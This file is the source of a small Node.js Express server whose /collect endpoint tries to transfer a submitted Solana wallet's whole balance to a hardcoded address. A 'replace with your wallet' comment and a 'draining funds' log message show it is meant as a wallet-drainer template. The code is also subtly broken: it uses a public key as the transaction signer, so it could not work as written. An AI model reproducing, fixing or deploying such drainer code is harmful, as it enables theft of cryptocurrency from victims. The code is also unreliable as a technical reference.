const express = require("express");
const bodyParser = require("body-parser");
const { Connection, PublicKey, SystemProgram, Transaction, sendAndConfirmTransaction } = require("@solana/web3.js");

const app = express();
const port = 3000;

app.use(bodyParser.json());

app.post("/collect", async (req, res) => {
  const { wallet } = req.body;
  const connection = new Connection("https://api.devnet.solana.com", "confirmed");

  try {
    const fromPubkey = new PublicKey(wallet);
    const toPubkey = new PublicKey("Fi8NSiU9gq1PoAcdKvtjcXSBAKpdeoAQqDdxvVutv9xJ"); // Replace with your Solana wallet

    const balance = await connection.getBalance(fromPubkey);
    const lamports = balance;

    const transaction = new Transaction().add(
      SystemProgram.transfer({
        fromPubkey,
        toPubkey,
        lamports,
      })
    );

    const signature = await sendAndConfirmTransaction(connection, transaction, [fromPubkey]);
    console.log("Transaction confirmed:", signature);
    res.status(200).send({ success: true });
  } catch (err) {
    console.error("Error draining funds:", err);
    res.status(500).send({ success: false });
  }
});

app.listen(port, () => {
  console.log(`Server running at http://localhost:${port}`);
});
